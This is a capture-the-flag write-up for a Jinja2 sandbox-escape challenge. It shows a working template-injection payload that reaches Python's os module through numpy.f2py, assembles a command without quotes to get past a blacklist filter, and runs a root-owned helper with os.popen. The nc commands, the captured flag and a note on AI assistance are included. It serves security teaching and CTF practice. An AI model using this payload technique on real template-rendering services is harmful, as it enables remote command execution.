# Challenge Overview
`JinJail` is a Jinja2 sandbox challenge exposed over TCP (`nc`).  
The service renders user input with `SandboxedEnvironment`, but explicitly adds `numpy` into template globals and protects input with a blacklist-based WAF.

# Initial Analysis
The following commands were used to inspect the challenge files:

```bash
ls
sed -n '1,200p' app.py
sed -n '1,200p' fix.c
sed -n '1,200p' Dockerfile
cat requirements.txt
```

Key findings from source review:

1. `app.py`:
   - Uses `jinja2.sandbox.SandboxedEnvironment`.
   - Adds `numpy` to globals: `env.globals["numpy"] = numpy`.
   - Applies `waf(content)` before rendering.
   - WAF blocks many dangerous substrings and blocks quotes (`'`, `"`), `+`, `-`, `/`, `\`, `|`.
   - Length limit: 275 chars.
2. `fix.c`:
   - SUID root helper binary `/fix`.
   - If first arg equals `help` (case-insensitive via `strcasecmp`), it runs `cat /root/flag.txt`.
3. `Dockerfile`:
   - Compiles `/fix`, sets mode `4755`, and serves `app.py` via `socat`.

Runtime probing commands used during validation:

```bash
docker build -t jinjail .
docker run -d -p 13337:13337 --name jinjail_test jinjail
printf '{{numpy}}\\n' | nc 127.0.0.1 13337
printf '{{numpy.f2py.os}}\\n' | nc 127.0.0.1 13337
```

The last command returned `<module 'os' (frozen)>`, which is the critical escape primitive.

# Vulnerability Identification
The exploit is possible because:

1. `numpy` is exposed directly to untrusted templates.
2. `numpy.f2py.os` provides direct access to Python's `os` module.
3. Jinja sandbox blocks underscore-prefixed attributes, but `f2py` and `os` are public attributes.
4. The WAF is blacklist-based and can be bypassed by building command strings without quotes.

Technical string construction used to bypass quote restrictions:

```bash
python3 - <<'PY'
import numpy
s = str(numpy.fix)
print(s)
print('s[10:13] ->', s[10:13])
print('s[9:10] ->', repr(s[9:10]))
print('numpy.base_repr(812077,36) ->', numpy.base_repr(812077,36))
PY
```

Observed values:
- `s[10:13] -> fix`
- `s[9:10] -> ' '` (space)
- `numpy.base_repr(812077,36) -> HELP`

So the command `/fix HELP` can be assembled as:
- `/` from `numpy.f2py.os.sep`
- `fix` from `s[10:13]`
- space from `s[9:10]`
- `HELP` from `numpy.base_repr(812077,36)`

# Exploitation
Final payload:

```jinja
{% set s = numpy.fix~numpy %}{{ numpy.f2py.os.popen(numpy.f2py.os.sep ~ s[10:13] ~ s[9:10] ~ numpy.base_repr(812077,36)).read() }}
```

Exact exploit command used on the provided instance:

```bash
payload='{% set s = numpy.fix~numpy %}{{ numpy.f2py.os.popen(numpy.f2py.os.sep ~ s[10:13] ~ s[9:10] ~ numpy.base_repr(812077,36)).read() }}'
printf '%s\n' "$payload" | nc challenges.1pc.tf 42370
```

Why this works:

1. `numpy.fix~numpy` creates a string containing `fix` and spaces without quotes.
2. String slices extract `fix` and one space.
3. `numpy.base_repr(812077,36)` yields `HELP`, which passes `strcasecmp(argv[1], "help") == 0` in `/fix`.
4. `os.popen('/fix HELP').read()` executes the SUID helper and returns the flag output.

# Files Used
- `app.py`
  - Purpose: main challenge logic and WAF behavior.
  - Usage: inspected via `sed -n '1,200p' app.py`.
- `fix.c`
  - Purpose: privileged helper behavior (`help` argument check).
  - Usage: inspected via `sed -n '1,200p' fix.c`.
- `Dockerfile`
  - Purpose: confirms deployment details (`/fix` SUID, service entrypoint).
  - Usage: inspected via `sed -n '1,200p' Dockerfile`; built with `docker build -t jinjail .`.
- `requirements.txt`
  - Purpose: dependency list (`Jinja2`, `numpy`).
  - Usage: inspected via `cat requirements.txt`.
- `submission_jinjail/payload.txt`
  - Purpose: stores the final exploit payload.
  - Usage: executed with `cat submission_jinjail/payload.txt | nc challenges.1pc.tf 42370`.
- `submission_jinjail/solve.py`
  - Purpose: automated exploit script (reads payload, connects, sends, prints flag).
  - Usage: `python3 submission_jinjail/solve.py --host challenges.1pc.tf --port 42370`.
- `submission_jinjail/WRITEUP.md`
  - Purpose: official writeup document.
  - Usage: submission artifact.

# How to Reproduce
Dependencies:

1. `python3` (tested with 3.11).
2. `nc` (`netcat`).
3. Optional local validation: `docker`.

Reproduction commands (remote instance):

```bash
cd submission_jinjail

# Optional: verify the offset/encoding constants used in payload construction
python3 - <<'PY'
import numpy
s = str(numpy.fix)
print(s[10:13], repr(s[9:10]), numpy.base_repr(812077,36))
PY

# Manual exploit via nc + payload file
cat payload.txt | nc challenges.1pc.tf 42370

# Automated exploit script
python3 solve.py --host challenges.1pc.tf --port 42370
```

Local container validation commands used during analysis:

```bash
docker build -t jinjail .
docker run -d -p 13337:13337 --name jinjail_test jinjail
printf '{{numpy.f2py.os}}\\n' | nc 127.0.0.1 13337
```

# Flag
`C2C{damnnn_i_love_numpy_a8b8dbac0eb5}`

# Proof of Exploit
Manual payload execution output:

```text
>>> C2C{damnnn_i_love_numpy_a8b8dbac0eb5}
```

Automated script execution output:

```text
>>> C2C{damnnn_i_love_numpy_a8b8dbac0eb5}
[+] Flag: C2C{damnnn_i_love_numpy_a8b8dbac0eb5}
```

# AI Usage Disclosure
Did you use AI? → Yes  
Model → gpt-5.3-codex xhigh  
Subscription → ChatGPT Business  
Prompts Used → prompts.txt  
Verification → Every generated claim was validated by running commands locally and remotely (`nc` and `python3 solve.py`), checking live outputs, and correcting payload details until the exploit consistently returned the flag.

# Lessons Learned
1. Blacklist WAFs are brittle; blocking strings/operators is not equivalent to safe evaluation.
2. Exposing large modules (like `numpy`) to templates can indirectly expose dangerous capabilities (`os` via `numpy.f2py`).
3. Jinja sandboxing is not sufficient if dangerous objects are placed in template globals.
4. Privileged helper binaries (`setuid`) amplify template-injection impact from information disclosure to full flag read.
